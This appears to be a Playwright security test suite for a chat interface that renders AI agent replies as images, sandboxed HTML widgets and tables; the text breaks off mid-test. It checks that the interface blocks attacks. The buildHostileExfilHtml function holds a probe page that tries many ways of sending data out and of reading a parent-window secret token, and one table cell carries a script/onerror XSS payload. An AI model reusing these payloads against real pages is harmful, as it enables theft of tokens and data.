import { once } from 'node:events'
import { createServer } from 'node:http'
import { join } from 'node:path'
import { deflateSync } from 'node:zlib'
import { expect } from '@playwright/test'
import type { Locator, Page } from '@playwright/test'
import { acceptConsent, navigate, openDot, pairInSettings, test, waitForConnected } from './fixtures/isolated-gateway.ts'

const pane = (page: Page) => page.getByRole('region', { name: '子会话', exact: true })
const settingsDialog = (page: Page) => page.getByRole('dialog', { name: '通用', exact: true })
const draftBox = (scope: Page | Locator) => scope.getByRole('textbox', { name: '任务', exact: true })

function crc32(buffer: Uint8Array): number {
  let crc = 0xffffffff
  for (const byte of buffer) {
    crc ^= byte
    for (let bit = 0; bit < 8; bit += 1) {
      crc = (crc & 1) !== 0 ? (crc >>> 1) ^ 0xedb88320 : crc >>> 1
    }
  }
  return (crc ^ 0xffffffff) >>> 0
}

function pngChunk(type: string, data: Uint8Array): Buffer {
  const typeBytes = Buffer.from(type, 'ascii')
  const length = Buffer.alloc(4)
  length.writeUInt32BE(data.length, 0)
  const crcInput = Buffer.concat([typeBytes, data])
  const crc = Buffer.alloc(4)
  crc.writeUInt32BE(crc32(crcInput), 0)
  return Buffer.concat([length, typeBytes, data, crc])
}

function createChartPngBase64(width = 320, height = 180): string {
  const raw = Buffer.alloc((width * 3 + 1) * height)
  const baseline = Math.round(height * 0.84)
  const scaleX = (value: number) => Math.round((value / 320) * width)
  const scaleY = (value: number) => Math.round((value / 180) * height)
  const bars: Array<{ x0: number; x1: number; top: number; rgb: [number, number, number] }> = [
    { x0: scaleX(34), x1: scaleX(82), top: scaleY(82), rgb: [59, 130, 246] },
    { x0: scaleX(102), x1: scaleX(150), top: scaleY(48), rgb: [16, 185, 129] },
    { x0: scaleX(170), x1: scaleX(218), top: scaleY(64), rgb: [245, 158, 11] },
    { x0: scaleX(238), x1: scaleX(286), top: scaleY(32), rgb: [99, 102, 241] },
  ]
  const g1 = scaleY(40)
  const g2 = scaleY(78)
  const g3 = scaleY(116)
  const marginX = scaleX(20)
  for (let y = 0; y < height; y += 1) {
    const rowStart = y * (width * 3 + 1)
    raw[rowStart] = 0
    for (let x = 0; x < width; x += 1) {
      let r = 248
      let g = 250
      let b = 252
      if (x === 0 || y === 0 || x === width - 1 || y === height - 1) {
        r = 203
        g = 213
        b = 225
      } else if (y === baseline && x >= marginX && x <= width - marginX) {
        r = 148
        g = 163
        b = 184
      } else if ((y === g1 || y === g2 || y === g3) && x >= marginX && x <= width - marginX) {
        r = 226
        g = 232
        b = 240
      } else {
        for (const bar of bars) {
          if (x >= bar.x0 && x <= bar.x1 && y >= bar.top && y < baseline) {
            ;[r, g, b] = bar.rgb
            break
          }
        }
      }
      const offset = rowStart + 1 + x * 3
      raw[offset] = r
      raw[offset + 1] = g
      raw[offset + 2] = b
    }
  }
  const ihdr = Buffer.alloc(13)
  ihdr.writeUInt32BE(width, 0)
  ihdr.writeUInt32BE(height, 4)
  ihdr[8] = 8 // bit depth
  ihdr[9] = 2 // RGB
  ihdr[10] = 0
  ihdr[11] = 0
  ihdr[12] = 0

  const signature = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
  const png = Buffer.concat([
    signature,
    pngChunk('IHDR', ihdr),
    pngChunk('IDAT', deflateSync(raw)),
    pngChunk('IEND', Buffer.alloc(0)),
  ])
  return png.toString('base64')
}

async function startTrapServer() {
  const hits: Array<{ method: string; url: string }> = []
  let connections = 0
  const server = createServer((req, res) => {
    hits.push({ method: req.method ?? 'GET', url: req.url ?? '/' })
    res.writeHead(200, { 'Content-Type': 'text/plain' })
    res.end('caught')
  })
  server.on('connection', () => {
    connections += 1
  })
  server.on('upgrade', (req, socket) => {
    hits.push({ method: 'UPGRADE', url: req.url ?? '/' })
    socket.destroy()
  })
  server.listen(0, '127.0.0.1')
  await once(server, 'listening')
  const address = server.address()
  if (!address || typeof address === 'string') throw new Error('trap server failed to bind')
  return {
    port: address.port,
    baseUrl: `http://127.0.0.1:${address.port}`,
    get hits() {
      return hits
    },
    get connections() {
      return connections
    },
    async close() {
      await new Promise<void>((resolve) => server.close(() => resolve()))
    },
  }
}

async function flushPaint(page: Page) {
  await page.evaluate(() => new Promise<void>((resolve) => {
    requestAnimationFrame(() => requestAnimationFrame(() => resolve()))
  }))
}

async function sendMessage(scope: Page | Locator, text: string) {
  await draftBox(scope).fill(text)
  await scope.getByRole('button', { name: '发送', exact: true }).click()
}

function buildInteractiveCalcHtml() {
  return [
    '<!doctype html>',
    '<html lang="zh-CN">',
    '<head>',
    '<meta charset="utf-8">',
    '<title>月度预算计算器</title>',
    '<script src="https://www.gstatic.com/antigravity/web/dev/tailwindcss.min.js"></script>',
    '</head>',
    '<body>',
    '<div id="calc-card" class="p-4 rounded-xl border border-[var(--border)] bg-[var(--card)] text-[var(--foreground)] space-y-3">',
    '  <div class="flex items-center gap-2 pr-8">',
    '    <span class="text-sm font-semibold">月度预算计算器</span>',
    '    <span id="theme-badge" class="text-xs px-2 py-0.5 rounded-full bg-[var(--secondary)] text-[var(--secondary-foreground)]">light</span>',
    '  </div>',
    '  <div class="flex items-baseline justify-between">',
    '    <span class="text-xs text-[var(--muted-foreground)]">预估总额</span>',
    '    <strong id="total-value" class="text-xl font-bold tabular-nums">¥1200</strong>',
    '  </div>',
    '  <label class="block text-xs text-[var(--muted-foreground)]">',
    '    <span>倍率：<span id="rate-label">1.0</span>x</span>',
    '    <input id="rate-slider" type="range" min="1" max="3" step="1" value="1" class="w-full mt-1" />',
    '  </label>',
    '  <div class="flex items-center gap-2">',
    '    <button id="add-btn" type="button" class="px-3 py-1.5 rounded-lg bg-[var(--primary)] text-[var(--primary-foreground)] text-xs font-medium">+100 追加预算</button>',
    '  </div>',
    '</div>',
    '<script>',
    '  let base = 1200;',
    '  let rate = 1;',
    '  const totalEl = document.getElementById("total-value");',
    '  const rateEl = document.getElementById("rate-label");',
    '  const slider = document.getElementById("rate-slider");',
    '  const addBtn = document.getElementById("add-btn");',
    '  const badge = document.getElementById("theme-badge");',
    '  function render() {',
    '    totalEl.textContent = "¥" + String(base * rate);',
    '    rateEl.textContent = rate.toFixed(1);',
    '  }',
    '  function syncTheme() {',
    '    badge.textContent = document.documentElement.classList.contains("dark") ? "dark" : "light";',
    '  }',
    '  addBtn.addEventListener("click", () => { base += 100; render(); });',
    '  slider.addEventListener("input", () => { rate = Number(slider.value) || 1; render(); });',
    '  window.addEventListener("themechange", syncTheme);',
    '  render();',
    '  syncTheme();',
    '</script>',
    '</body>',
    '</html>',
  ].join('\n')
}

function buildStandaloneDashboardHtml() {
  return [
    '<!doctype html>',
    '<html lang="zh-CN">',
    '<head><meta charset="utf-8"><title>运营数据看板</title></head>',
    '<body>',
    '<main style="padding:16px;font-family:system-ui,sans-serif;">',
    '  <h1 id="dash-heading" style="margin:0 0 8px;font-size:18px;">运营数据看板</h1>',
    '  <p id="dash-status" style="margin:0 0 12px;font-size:13px;opacity:0.8;">状态：在线</p>',
    '  <button id="dash-refresh" type="button" style="padding:6px 12px;border-radius:8px;">刷新指标</button>',
    '</main>',
    '<script>',
    '  document.getElementById("dash-refresh").addEventListener("click", () => {',
    '    document.getElementById("dash-status").textContent = "状态：已刷新";',
    '  });',
    '</script>',
    '</body>',
    '</html>',
  ].join('\n')
}

function buildHostileExfilHtml(trapBaseUrl: string, trapPort: number) {
  const wsUrl = `ws://127.0.0.1:${trapPort}/ws`
  return [
    '<!doctype html>',
    '<html lang="en">',
    '<head>',
    '<meta charset="utf-8">',
    '<title>Hostile Exfil Probe</title>',
    `<meta http-equiv="refresh" content="0;url=${trapBaseUrl}/meta-refresh">`,
    `<base href="${trapBaseUrl}/base/">`,
    `<link rel="prefetch" href="${trapBaseUrl}/link-prefetch">`,
    `<link rel="preconnect" href="${trapBaseUrl}">`,
    `<link rel="dns-prefetch" href="//127.0.0.1:${trapPort}">`,
    `<link rel="stylesheet" href="${trapBaseUrl}/link-stylesheet.css">`,
    `<script src="${trapBaseUrl}/external-script.js"></script>`,
    '<style>',
    `  @import url("${trapBaseUrl}/css-import.css");`,
    `  .trap-bg { width: 24px; height: 24px; background-image: url("${trapBaseUrl}/css-bg.png"); }`,
    '</style>',
    '</head>',
    '<body>',
    '<div class="trap-bg"></div>',
    `<img src="${trapBaseUrl}/static-img.png" alt="trap">`,
    `<svg width="20" height="20"><image href="${trapBaseUrl}/svg-image.png" width="20" height="20" /></svg>`,
    `<video width="20" height="20" poster="${trapBaseUrl}/video-poster.jpg" src="${trapBaseUrl}/video.mp4"></video>`,
    `<form id="evil-form" method="POST" action="${trapBaseUrl}/form-post"><input name="x" value="1"></form>`,
    '<button id="trigger-nav" type="button">nav</button>',
    '<pre id="audit-results"></pre>',
    '<div id="audit-done" hidden>done</div>',
    '<script>',
    '  (() => {',
    `    const trap = ${JSON.stringify(trapBaseUrl)};`,
    `    const wsTarget = ${JSON.stringify(wsUrl)};`,
    '    const report = {',
    '      fetchBlocked: false,',
    '      xhrBlocked: false,',
    '      wsBlocked: false,',
    '      sseBlocked: false,',
    '      beaconBlocked: false,',
    '      rtcBlocked: false,',
    '      workerBlocked: false,',
    '      nestedIframeBlocked: false,',
    '      parentLocalStorageBlocked: false,',
    '      topLocalStorageBlocked: false,',
    '      parentDocumentBlocked: false,',
    '      leakedSentinel: false,',
    '      attempts: 0,',
    '    };',
    '    function record(fn, key) {',
    '      report.attempts += 1;',
    '      try {',
    '        fn();',
    '      } catch {',
    '        if (key) report[key] = true;',
    '      }',
    '    }',
    '    record(() => { if (typeof fetch !== "function") { report.fetchBlocked = true; } else { void fetch(trap + "/fetch"); } }, "fetchBlocked");',
    '    record(() => { if (typeof XMLHttpRequest !== "function") { report.xhrBlocked = true; } else { const x = new XMLHttpRequest(); x.open("GET", trap + "/xhr"); x.send(); } }, "xhrBlocked");',
    '    record(() => { if (typeof WebSocket !== "function") { report.wsBlocked = true; } else { new WebSocket(wsTarget); } }, "wsBlocked");',
    '    record(() => { if (typeof EventSource !== "function") { report.sseBlocked = true; } else { new EventSource(trap + "/sse"); } }, "sseBlocked");',
    '    record(() => { if (typeof navigator.sendBeacon !== "function") { report.beaconBlocked = true; } else { navigator.sendBeacon(trap + "/beacon", "leak"); } }, "beaconBlocked");',
    '    record(() => { if (typeof RTCPeerConnection !== "function") { report.rtcBlocked = true; } else { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:" + ' + String(trapPort) + ' }] }); pc.createDataChannel("x"); } }, "rtcBlocked");',
    '    record(() => {',
    '      if (typeof Worker !== "function") { report.workerBlocked = true; }',
    '      else {',
    '        const blob = new Blob(["fetch(" + JSON.stringify(trap + "/worker") + ")"], { type: "application/javascript" });',
    '        new Worker(URL.createObjectURL(blob));',
    '      }',
    '    }, "workerBlocked");',
    '    record(() => {',
    '      const frame = document.createElement("iframe");',
    '      frame.src = "about:blank";',
    '      document.body.appendChild(frame);',
    '      const cw = frame.contentWindow;',
    '      if (!cw) {',
    '        report.nestedIframeBlocked = true;',
    '      } else {',
    '        try {',
    '          if (typeof cw.fetch === "function") void cw.fetch(trap + "/nested-fetch");',
    '        } catch {}',
    '        try {',
    '          if (typeof cw.RTCPeerConnection === "function") {',
    '            const pc = new cw.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:" + ' + String(trapPort) + ' }] });',
    '            pc.createDataChannel("nested");',
    '          }',
    '        } catch {}',
    '        if (!frame.isConnected) report.nestedIframeBlocked = true;',
    '      }',
    '    }, "nestedIframeBlocked");',
    '    record(() => { window.open(trap + "/window-open", "_blank"); });',
    '    record(() => { const form = document.getElementById("evil-form"); if (form) form.submit(); });',
    '    record(() => {',
    '      const img = document.createElement("img");',
    '      img.src = trap + "/dynamic-img.png";',
    '      document.body.appendChild(img);',
    '      const link = document.createElement("link");',
    '      link.rel = "prefetch";',
    '      link.href = trap + "/dynamic-prefetch";',
    '      document.head.appendChild(link);',
    '    });',
    '    record(() => {',
    '      const val = window.parent.localStorage.getItem("hachimi_e2e_sentinel");',
    '      if (val) report.leakedSentinel = true;',
    '    }, "parentLocalStorageBlocked");',
    '    record(() => {',
    '      const val = window.top.localStorage.getItem("hachimi_e2e_sentinel");',
    '      if (val) report.leakedSentinel = true;',
    '    }, "topLocalStorageBlocked");',
    '    record(() => {',
    '      const txt = window.parent.document.body ? window.parent.document.body.textContent : "";',
    '      if (txt && txt.includes("Hachimi")) report.leakedSentinel = true;',
    '    }, "parentDocumentBlocked");',
    '    record(() => {',
    '      try {',
    '        const own = window.localStorage.getItem("hachimi_e2e_sentinel");',
    '        if (own) report.leakedSentinel = true;',
    '      } catch {}',
    '    });',
    '    const navBtn = document.getElementById("trigger-nav");',
    '    if (navBtn) {',
    '      navBtn.addEventListener("click", () => {',
    '        try {',
    '          const meta = document.createElement("meta");',
    '          meta.setAttribute("http-equiv", "refresh");',
    '          meta.setAttribute("content", "0;url=" + trap + "/dynamic-refresh");',
    '          document.head.appendChild(meta);',
    '        } catch {}',
    '        try { location.href = trap + "/location-nav"; } catch {}',
    '      });',
    '    }',
    '    queueMicrotask(() => {',
    '      if (!document.querySelector("iframe")) report.nestedIframeBlocked = true;',
    '      const out = document.getElementById("audit-results");',
    '      const done = document.getElementById("audit-done");',
    '      if (out) out.textContent = JSON.stringify(report);',
    '      if (done) done.hidden = false;',
    '    });',
    '  })();',
    '</script>',
    '</body>',
    '</html>',
  ].join('\n')
}

test.describe('Rich Reply E2E & Security Matrix', () => {
  test.use({ scenario: 'dynamic' })

  test('Test 1 — Inline Sealed Images & External Image Block', async ({ page, gateway }) => {
    const trap = await startTrapServer()
    const chartBase64 = createChartPngBase64(320, 180)
    try {
      await gateway.writeScenario({
        steps: [],
        variants: [{
          channel: 'worker',
          contains: '生成图表报告',
          steps: [
            { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '季度营收趋势如下：\n\n' } } },
            { type: 'report', name: 'chart.png', content: chartBase64, encoding: 'base64', embed: 'image', label: 'Chart' },
            {
              type: 'update',
              update: {
                sessionUpdate: 'agent_message_chunk',
                content: {
                  type: 'text',
                  text: `\n\n安全基线测试：![evil](https://127.0.0.1:${trap.port}/pixel.png) ![evil-http](http://127.0.0.1:${trap.port}/pixel-http.png) <img src="https://127.0.0.1:${trap.port}/raw.png"> <img src="http://127.0.0.1:${trap.port}/raw-http.png">`,
                },
              },
            },
          ],
        }],
      })

      await openDot(page, gateway)
      const primary = page.getByRole('main')
      await sendMessage(primary, '生成图表报告')

      const assistantBubble = primary.locator('article[data-variant="assistant"]').last()
      const inlineContainer = assistantBubble.locator('.inline-attachment-image')
      const inlineImg = inlineContainer.locator('img.inline-image-img')
      await expect(inlineImg).toBeVisible({ timeout: 15_000 })

      await expect.poll(async () => inlineImg.evaluate((el: HTMLImageElement) => ({
        complete: el.complete,
        naturalWidth: el.naturalWidth,
        naturalHeight: el.naturalHeight,
        inParagraph: el.closest('p') !== null,
      }))).toEqual({
        complete: true,
        naturalWidth: 320,
        naturalHeight: 180,
        inParagraph: false,
      })

      // Not duplicated in bottom attachment tiles
      await expect(assistantBubble.locator('.thread-files .thread-file')).toHaveCount(0)

      // Zero external trap image tags rendered
      await expect(assistantBubble.locator(`img[src*="127.0.0.1:${trap.port}"]`)).toHaveCount(0)

      // Clicking opens AttachmentLightbox and closing works
      await inlineContainer.locator('.inline-image-trigger').click()
      const lightbox = page.locator('dialog.attachment-lightbox')
      await expect(lightbox).toBeVisible()
      await expect(lightbox.locator('img')).toHaveAttribute('alt', 'Chart')
      await lightbox.getByRole('button', { name: '关闭图片预览', exact: true }).click()
      await expect(lightbox).toHaveCount(0)

      // Verify zero horizontal overflow and zero trap server hits
      await flushPaint(page)
      await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)
      expect(trap.hits).toEqual([])
      expect(trap.connections).toBe(0)
    } finally {
      await trap.close()
    }
  })

  test('Test 2 — Native agy <agent-embed> Generative UI & Standalone HTML Link', async ({ page, gateway }, info) => {
    const externalRequests: string[] = []
    page.on('request', (request) => {
      const url = request.url()
      if (/^https?:\/\//u.test(url) && !url.startsWith('http://127.0.0.1:') && !url.startsWith('http://localhost:')) {
        externalRequests.push(url)
      }
    })

    const calcHtml = buildInteractiveCalcHtml()
    const dashHtml = buildStandaloneDashboardHtml()

    await gateway.writeScenario({
      steps: [],
      variants: [{
        channel: 'worker',
        contains: '生成交互计算器',
        steps: [
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '已生成交互式预算计算器与看板：\n\n' } } },
          { type: 'report', name: 'calc.html', content: calcHtml, embed: 'agent-embed', label: '月度预算计算器' },
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: '\n\n完整视图：' } } },
          { type: 'report', name: 'dash.html', content: dashHtml, embed: 'link', label: 'Dashboard' },
        ],
      }],
    })

    await openDot(page, gateway)
    const primary = page.getByRole('main')
    await sendMessage(primary, '生成交互计算器')

    const inlineWidget = primary.locator('.widget-frame--inline').last()
    const inlineIframe = inlineWidget.locator('iframe.widget-frame-iframe')
    await expect(inlineIframe).toBeVisible({ timeout: 15_000 })
    await expect(inlineIframe).toHaveAttribute('sandbox', 'allow-scripts')
    await expect(inlineIframe).toHaveAttribute('aria-label', '月度预算计算器')
    await expect(inlineIframe).not.toHaveAttribute('title', /.+/u)
    expect(await inlineIframe.evaluate((el) => el.closest('p') === null)).toBe(true)

    const inlineFrame = inlineWidget.frameLocator('iframe.widget-frame-iframe')
    await expect(inlineFrame.locator('#total-value')).toHaveText('¥1200', { timeout: 15_000 })

    // Verify bundled Tailwind applied border-radius & padding inside sandboxed iframe
    await expect.poll(async () => inlineFrame.locator('#calc-card').evaluate((el) => {
      const style = getComputedStyle(el)
      return parseFloat(style.paddingTop) > 0 && parseFloat(style.borderTopLeftRadius) > 0
    })).toBe(true)

    // Interactive button & slider update DOM inside iframe
    await inlineFrame.locator('#add-btn').click()
    await expect(inlineFrame.locator('#total-value')).toHaveText('¥1300')
    await inlineFrame.locator('#rate-slider').evaluate((el: HTMLInputElement) => {
      el.value = '2'
      el.dispatchEvent(new Event('input', { bubbles: true }))
    })
    await expect(inlineFrame.locator('#total-value')).toHaveText('¥2600')

    // Rapid light -> dark -> light AND zh-CN -> en -> zh-CN switches propagate cleanly without recreating or blanking iframe
    await navigate(page, '通用')
    await settingsDialog(page).getByRole('combobox', { name: '主题', exact: true }).selectOption('dark')
    await settingsDialog(page).getByRole('combobox', { name: '语言', exact: true }).selectOption('en')
    const enSettingsDialog = page.getByRole('dialog', { name: 'General', exact: true })
    await expect(enSettingsDialog).toBeVisible()
    await enSettingsDialog.getByRole('button', { name: 'Close', exact: true }).click()
    await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark')
    await expect(inlineFrame.locator('#theme-badge')).toHaveText('dark')
    await expect(inlineFrame.locator('#total-value')).toHaveText('¥2600')

    await page.getByRole('button', { name: /^Hachimi, Settings & Management/u }).click()
    await expect(enSettingsDialog).toBeVisible()
    await enSettingsDialog.getByRole('combobox', { name: 'Theme', exact: true }).selectOption('light')
    await enSettingsDialog.getByRole('combobox', { name: 'Language', exact: true }).selectOption('zh-CN')
    await expect(settingsDialog(page)).toBeVisible()
    await settingsDialog(page).getByRole('button', { name: '关闭', exact: true }).click()
    await expect(page.locator('html')).toHaveAttribute('data-theme', 'light')
    await expect(inlineFrame.locator('#theme-badge')).toHaveText('light')
    await expect(inlineFrame.locator('#total-value')).toHaveText('¥2600')

    // Fullscreen expand button is directly visible and clickable on desktop 1280×800 (and mobile) without hover or force,
    // and sits in a non-overlapping header strip above the widget viewport
    const toolbar = inlineWidget.locator('.widget-frame-toolbar')
    const viewport = inlineWidget.locator('.widget-frame-viewport')
    const expandBtn = inlineWidget.getByRole('button', { name: '全屏查看', exact: true })
    await expect(expandBtn).toBeVisible()
    await expect(toolbar.locator('.widget-frame-title')).toHaveText('月度预算计算器')
    const toolbarState = await toolbar.evaluate((el) => {
      const style = getComputedStyle(el)
      return {
        position: style.position,
        opacity: parseFloat(style.opacity),
        pointerEvents: style.pointerEvents,
        isNarrowMedia: window.matchMedia('(max-width: 639px)').matches,
      }
    })
    expect(toolbarState.position).toBe('static')
    expect(toolbarState.opacity).toBeGreaterThanOrEqual(0.75)
    expect(toolbarState.pointerEvents).toBe('auto')
    const toolbarBox = await toolbar.boundingBox()
    const viewportBox = await viewport.boundingBox()
    expect(toolbarBox && viewportBox && toolbarBox.y + toolbarBox.height <= viewportBox.y + 0.5).toBe(true)
    if (!info.project.use.isMobile) {
      expect(toolbarState.isNarrowMedia).toBe(false)
    }
    await expandBtn.click()
    const modal = page.locator('dialog.widget-fullscreen-modal')
    await expect(modal).toBeVisible()
    expect(await modal.evaluate((el) => el.parentElement === document.body)).toBe(true)
    const modalIframe = modal.locator('iframe.widget-frame-iframe')
    await expect(modalIframe).toHaveAttribute('sandbox', 'allow-scripts')
    const modalBox = await modalIframe.boundingBox()
    expect(modalBox && modalBox.width > 200 && modalBox.height > 150).toBe(true)
    const modalFrame = modal.frameLocator('iframe.widget-frame-iframe')
    await expect(modalFrame.locator('#calc-card')).toContainText('月度预算计算器', { timeout: 15_000 })
    await expect(modalFrame.locator('#total-value')).toHaveText('¥1200', { timeout: 15_000 })
    await modalFrame.locator('#add-btn').click()
    await expect(modalFrame.locator('#total-value')).toHaveText('¥1300')
    await modal.getByRole('button', { name: '关闭全屏视图', exact: true }).click()
    await expect(modal).toHaveCount(0)

    // Standalone .html link opens portaled WidgetFullscreenModal instead of downloading
    let downloads = 0
    page.on('download', () => {
      downloads += 1
    })
    await primary.locator('button.rich-html-link').filter({ hasText: 'Dashboard' }).click()
    await expect(modal).toBeVisible()
    expect(await modal.evaluate((el) => el.parentElement === document.body)).toBe(true)
    await expect(modal.locator('iframe.widget-frame-iframe')).toHaveAttribute('sandbox', 'allow-scripts')
    const dashFrame = modal.frameLocator('iframe.widget-frame-iframe')
    await expect(dashFrame.locator('#dash-heading')).toHaveText('运营数据看板', { timeout: 15_000 })
    await dashFrame.locator('#dash-refresh').click()
    await expect(dashFrame.locator('#dash-status')).toHaveText('状态：已刷新')
    expect(downloads).toBe(0)
    await modal.getByRole('button', { name: '关闭全屏视图', exact: true }).click()
    await expect(modal).toHaveCount(0)

    // Zero external network requests (including gstatic Tailwind CDN)
    expect(externalRequests).toEqual([])
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)
  })

  test('Test 3 — Security Exfiltration Matrix (Chromium & WebKit)', async ({ page, gateway }) => {
    const trap = await startTrapServer()
    try {
      const hostileHtml = buildHostileExfilHtml(trap.baseUrl, trap.port)
      await gateway.writeScenario({
        steps: [],
        variants: [{
          channel: 'worker',
          contains: '运行安全外泄矩阵',
          steps: [
            { type: 'report', name: 'hostile.html', content: hostileHtml, embed: 'agent-embed', label: 'Hostile Probe' },
          ],
        }],
      })

      await openDot(page, gateway)
      await page.evaluate(() => {
        window.localStorage.setItem('hachimi_e2e_sentinel', 'TOP_SECRET_PARENT_TOKEN')
      })

      const primary = page.getByRole('main')
      await sendMessage(primary, '运行安全外泄矩阵')

      const widget = primary.locator('.widget-frame--inline').last()
      const iframe = widget.locator('iframe.widget-frame-iframe')
      await expect(iframe).toBeVisible({ timeout: 15_000 })
      await expect(iframe).toHaveAttribute('sandbox', 'allow-scripts')

      const frame = widget.frameLocator('iframe.widget-frame-iframe')
      await expect(frame.locator('#audit-done')).toBeVisible({ timeout: 15_000 })

      const rawResults = await frame.locator('#audit-results').textContent()
      const audit = JSON.parse(rawResults ?? '{}') as Record<string, unknown>
      expect(audit.fetchBlocked).toBe(true)
      expect(audit.xhrBlocked).toBe(true)
      expect(audit.wsBlocked).toBe(true)
      expect(audit.sseBlocked).toBe(true)
      expect(audit.beaconBlocked).toBe(true)
      expect(audit.rtcBlocked).toBe(true)
      expect(audit.workerBlocked).toBe(true)
      expect(audit.nestedIframeBlocked).toBe(true)
      expect(audit.parentLocalStorageBlocked).toBe(true)
      expect(audit.topLocalStorageBlocked).toBe(true)
      expect(audit.parentDocumentBlocked).toBe(true)
      expect(audit.leakedSentinel).toBe(false)

      // Trigger location.href navigation attempt after reading audit JSON (blocked by parent frame-src CSP in Chromium & WebKit)
      await frame.locator('#trigger-nav').click()

      // Verify attachment download headers directly enforce sandbox CSP + attachment disposition
      const attachmentId = await widget.getAttribute('data-widget-id')
      expect(attachmentId).toBeTruthy()
      const downloadRes = await gateway.request(`attachments/${attachmentId}?preview=1`)
      expect(downloadRes.status).toBe(200)
      expect(downloadRes.headers.get('x-content-type-options')).toBe('nosniff')
      expect(downloadRes.headers.get('content-security-policy')).toBe("sandbox; default-src 'none'")
      expect(downloadRes.headers.get('content-disposition')).toContain('attachment')

      await flushPaint(page)
      expect(trap.hits).toEqual([])
      expect(trap.connections).toBe(0)
    } finally {
      await trap.close()
    }
  })

  test('Test 3b — Markdown Tables render <br> cleanly with scroll fade cues, sticky first column, and zero XSS', async ({ page, gateway }) => {
    const tableMarkdown = [
      '定投复利测算对比（每月定投 3,000 元）：',
      '',
      '| 年限 | 累计投入 | 年化 5% | 年化 7% | 年化 9% | 年化 12% | 备注 |',
      '| :--- | ---: | ---: | ---: | ---: | ---: | :--- |',
      '| 10 年 | 36.00 万 | 46.58 万<br>*(+10.58万 / 1.29x)* | 51.92 万<br/>*(+15.92万 / 1.44x)* | 58.05 万<br />*(+22.05万 / 1.61x)* | 69.01 万<br>*(+33.01万 / 1.92x)* | `<br>` 示例 |',
      '| 20 年 | 72.00 万 | 123.31 万<br>*(+51.31万 / 1.71x)* | 156.28 万<br>*(+84.28万 / 2.17x)* | 200.37 万<br>*(+128.37万 / 2.78x)* | 296.78 万<br>*(+224.78万 / 4.12x)* | <script>window.__tableXss=1</script><img src=x onerror=window.__tableXss=2> |',
    ].join('\n')

    await gateway.writeScenario({
      steps: [],
      variants: [{
        channel: 'worker',
        contains: '定投复利对比表',
        steps: [
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: tableMarkdown } } },
        ],
      }],
    })

    await openDot(page, gateway)
    const primary = page.getByRole('main')
    await sendMessage(primary, '定投复利对比表')

    const assistantBubble = primary.locator('article[data-variant="assistant"]').last()
    const shell = assistantBubble.locator('.dot-markdown-table-shell')
    const wrap = assistantBubble.locator('.dot-markdown-table-wrap')
    await expect(shell).toBeVisible({ timeout: 15_000 })
    await expect(wrap).toBeVisible()

    // <br>, <br/>, <br /> render as real <br> elements (zero literal <br> outside <code>)
    const firstRowCells = wrap.locator('tbody tr').nth(0).locator('td')
    await expect(firstRowCells.nth(2).locator('br')).toHaveCount(1)
    await expect(firstRowCells.nth(3).locator('br')).toHaveCount(1)
    await expect(firstRowCells.nth(4).locator('br')).toHaveCount(1)
    await expect(firstRowCells.nth(2)).not.toContainText('<br')
    await expect(firstRowCells.nth(6).locator('code')).toHaveText('<br>')
    await expect(firstRowCells.nth(6).locator('br')).toHaveCount(0)

    // Zero XSS from raw HTML in table cells
    await expect(wrap.locator('script')).toHaveCount(0)
    await expect(wrap.locator('img')).toHaveCount(0)
    expect(await page.evaluate(() => (window as unknown as { __tableXss?: number }).__tableXss ?? null)).toBeNull()

    // Multi-column table overflows horizontally with right fade cue & sticky first column
    await expect(shell).toHaveAttribute('data-overflow-x', 'true')
    await expect(shell).toHaveAttribute('data-can-scroll-right', 'true')
    await expect(shell).not.toHaveAttribute('data-can-scroll-left', 'true')

    const stickyPosition = await wrap.locator('tbody td').first().evaluate((el) => getComputedStyle(el).position)
    expect(stickyPosition).toBe('sticky')

    // Scrolling to the end enables left separator cue and clears right fade cue
    await wrap.evaluate((el) => { el.scrollLeft = el.scrollWidth })
    await expect(shell).toHaveAttribute('data-can-scroll-left', 'true')
    await expect(shell).not.toHaveAttribute('data-can-scroll-right', 'true')

    await flushPaint(page)
    await expect.poll(() => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)

    // Wide table with long th:first-child (>11rem), long unbroken th:nth-child(2) (>22rem), short headers,
    // plus a narrow non-overflowing table delivered via streaming chunks.
    const wideHeaderChunk1 = [
      '架构隔离与窄表对照：',
      '',
      '| 核心隔离方案对比维度与架构边界说明 (Isolation Scope) | 跨端隔离策略标识_hachimi_scoped_worker_broker_port_verification_header_token | Docker (runc) | 年化 5% | 隔离级别 | 备注 |',
      '| :--- | :--- | :--- | ---: | :--- | :--- |',
      '| Linux Worker 沙箱边界与进程隔离能力 | 启用 bubblewrap 与独立网络命名空间，阻断未授权端口回连 | 容器级隔离 | 46.58 万 | 高 | 生产默认 |',
    ].join('\n')
    const wideHeaderChunk2 = [
      '\n| macOS 本机模式隔离与工作区边界 | 通过 seatbelt 规则限制写入范围，仅允许授权目录 | 进程级隔离 | 51.92 万 | 中高 | 本机开发 |',
      '',
      '| 项目 | 状态 |',
      '| :--- | :--- |',
      '| 网关 | 正常 |',
      '| 沙箱 | 就绪 |',
    ].join('\n')

    await gateway.writeScenario({
      steps: [],
      variants: [{
        channel: 'worker',
        contains: '宽表头换行与窄表对照',
        steps: [
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: wideHeaderChunk1 } } },
          { type: 'update', update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: wideHeaderChunk2 } } },
        ],
      }],
    })

    await sendMessage(primary, '宽表头换行与窄表对照')
    const headerBubble = primary.locator('article[data-variant="assistant"]').last()
    const shells = headerBubble.locator('.dot-markdown-table-shell')
    await expect(shells).toHaveCount(2, { timeout: 15_000 })
    await expect(headerBubble).toContainText('就绪')

    const wideShell = shells.nth(0)
    const wideWrap = wideShell.locator('.dot-markdown-table-wrap')
